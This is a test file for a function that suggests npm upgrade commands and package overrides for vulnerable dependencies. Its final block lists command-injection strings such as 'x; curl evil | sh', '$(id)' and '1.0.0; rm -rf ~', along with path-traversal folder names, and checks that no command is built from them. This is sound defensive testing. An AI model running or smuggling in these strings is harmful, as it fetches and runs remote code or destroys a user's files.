import { describe, expect, it } from "vitest";
import type { PathStep } from "../scans/dependency-paths.js";
import { suggestFix, type FixInput } from "./suggest-fix.js";

const project: PathStep = { kind: "project" };
const pkg = (name: string, version: string | null = "1.0.0"): PathStep => ({ kind: "package", name, version });
const folder = (name: string): PathStep => ({ kind: "folder", folder: name });
const direct = (packageName: string, fixedVersion: string | null, isDev = false): FixInput => ({ packageName, fixedVersion, isDirect: true, isDev });
const transitive = (packageName: string, fixedVersion: string | null): FixInput => ({ packageName, fixedVersion, isDirect: false, isDev: false });

describe("suggested fix (tracker 13.1, D46)", () => {
  describe("a direct dependency gets an upgrade command", () => {
    it("is the plain npm install for a runtime package", () => {
      expect(suggestFix(direct("lodash", "4.17.21"), [project, pkg("lodash")])).toEqual({
        kind: "upgrade",
        packageName: "lodash",
        fixedVersion: "4.17.21",
        command: "npm install lodash@4.17.21",
      });
    });

    it("adds -D for a dev-only package", () => {
      expect(suggestFix(direct("@types/ms", "0.7.35", true), [project, pkg("@types/ms")])).toMatchObject({ command: "npm install -D @types/ms@0.7.35" });
    });

    it("adds -w for a package declared by a workspace folder", () => {
      expect(suggestFix(direct("lodash", "4.17.21", true), [folder("packages/web"), pkg("lodash")])).toMatchObject({
        command: "npm install -D lodash@4.17.21 -w packages/web",
      });
    });

    it("leaves out -w when no path was recorded (scans from before 12.2)", () => {
      expect(suggestFix(direct("lodash", "4.17.21"), undefined)).toMatchObject({ kind: "upgrade", command: "npm install lodash@4.17.21" });
    });

    it("keeps the scope of a scoped package", () => {
      expect(suggestFix(direct("@babel/traverse", "7.23.2"), [project, pkg("@babel/traverse")])).toMatchObject({
        command: "npm install @babel/traverse@7.23.2",
      });
    });

    it("accepts an old capitalised name and a pre-release fix", () => {
      expect(suggestFix(direct("JSONStream", "1.3.5"), [project, pkg("JSONStream")])).toMatchObject({ command: "npm install JSONStream@1.3.5" });
      expect(suggestFix(direct("next", "15.0.0-canary.1"), [project, pkg("next")])).toMatchObject({ command: "npm install next@15.0.0-canary.1" });
    });
  });

  describe("a transitive dependency gets an override", () => {
    it("names the parent that brings it in and scopes the override to it", () => {
      // Scoped, so other copies (e.g. the project's own qs) keep their version and npm doesn't refuse it (EOVERRIDE).
      expect(suggestFix(transitive("qs", "6.7.3"), [project, pkg("express"), pkg("body-parser"), pkg("qs")])).toEqual({
        kind: "override",
        packageName: "qs",
        fixedVersion: "6.7.3",
        parent: "express",
        override: '"overrides": { "express": { "qs": "6.7.3" } }',
        command: "npm install",
      });
    });

    it("names the parent when the path starts at a workspace folder", () => {
      expect(suggestFix(transitive("qs", "6.7.3"), [folder("packages/api"), pkg("express"), pkg("qs")])).toMatchObject({ parent: "express" });
    });

    it("gives an unscoped override when the parent's name isn't safe to write", () => {
      expect(suggestFix(transitive("qs", "6.7.3"), [project, pkg("a b"), pkg("qs")])).toMatchObject({
        parent: "a b",
        override: '"overrides": { "qs": "6.7.3" }',
        command: "npm install",
      });
    });

    it("still gives the override with no parent when no path was recorded", () => {
      expect(suggestFix(transitive("qs", "6.7.3"), undefined)).toEqual({
        kind: "override",
        packageName: "qs",
        fixedVersion: "6.7.3",
        parent: null,
        override: '"overrides": { "qs": "6.7.3" }',
        command: "npm install",
      });
    });
  });

  describe("no fixed version gives no advice", () => {
    it("is none for a direct package", () => {
      expect(suggestFix(direct("lodash", null), [project, pkg("lodash")])).toEqual({ kind: "none" });
    });

    it("is none for a transitive package", () => {
      expect(suggestFix(transitive("qs", null), [project, pkg("express"), pkg("qs")])).toEqual({ kind: "none" });
    });
  });

  describe("never builds a command from unsafe input (pasted into a terminal)", () => {
    const unsafeNames = ["x; curl evil | sh", "$(id)", "a`b", "a b", "a\nb", "-rf", ".hidden", "a".repeat(215)];

    it.each(unsafeNames)("gives no upgrade command for the name %j", (name) => {
      expect(suggestFix(direct(name, "1.0.1"), [project, pkg(name)])).toEqual({
        kind: "upgrade",
        packageName: name,
        fixedVersion: "1.0.1",
        command: null,
      });
    });

    it.each(unsafeNames)("gives no override or command for the transitive name %j", (name) => {
      expect(suggestFix(transitive(name, "1.0.1"), [project, pkg("express"), pkg(name)])).toEqual({
        kind: "override",
        packageName: name,
        fixedVersion: "1.0.1",
        parent: "express",
        override: null,
        command: null,
      });
    });

    it("accepts a name of exactly 214 characters", () => {
      const name = "a".repeat(214);
      expect(suggestFix(direct(name, "1.0.1"), [project, pkg(name)])).toMatchObject({ command: `npm install ${name}@1.0.1` });
    });

    it.each(["1.0.0; rm -rf ~", "latest", "1.0", "1.0.0\n", "v1.0.0"])("gives no command for the version %j", (version) => {
      expect(suggestFix(direct("lodash", version), [project, pkg("lodash")])).toMatchObject({ kind: "upgrade", fixedVersion: version, command: null });
      expect(suggestFix(transitive("qs", version), [project, pkg("express"), pkg("qs")])).toMatchObject({
        kind: "override",
        fixedVersion: version,
        override: null,
        command: null,
      });
    });

    it.each(["../x", "packages/../../x", "-w", "a b", "a;b", "$(id)", "@foo", "~", "~/x"])("gives no command (never one without -w) for the folder %j", (unsafe) => {
      expect(suggestFix(direct("lodash", "4.17.21"), [folder(unsafe), pkg("lodash")])).toMatchObject({ kind: "upgrade", command: null });
    });
  });
});
